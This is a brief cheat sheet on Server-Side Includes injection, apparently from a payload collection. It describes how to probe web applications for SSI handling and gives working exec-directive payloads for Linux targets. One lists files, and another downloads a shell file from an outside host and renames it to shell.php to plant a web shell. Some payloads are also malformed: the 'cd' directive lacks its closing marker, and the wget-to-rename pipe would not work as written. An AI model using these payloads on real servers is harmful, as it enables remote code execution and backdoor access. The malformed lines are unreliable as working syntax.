# Server Side Includes Injection

The Server-Side Includes attack allows the exploitation of a web application by injecting scripts in HTML pages or executing arbitrary codes remotely. It can be exploited through manipulation of SSI in use in the application or force its use through user input fields.

It is possible to check if the application is properly validating input fields data by inserting characters that are used in SSI directives, like:

```< ! # = / . " - > and [a-zA-Z0-9]```

Another way to discover if the application is vulnerable is to verify the presence of pages with extension .stm, .shtm and .shtml.

# Linux examples:

List files of directory:

```<!--#exec cmd="ls" -->```

Access directories:

```<!--#exec cmd="cd /root/dir/">```

Execution script:

```<!--#exec cmd="wget http://mysite.com/shell.txt | rename shell.txt shell.php" -->```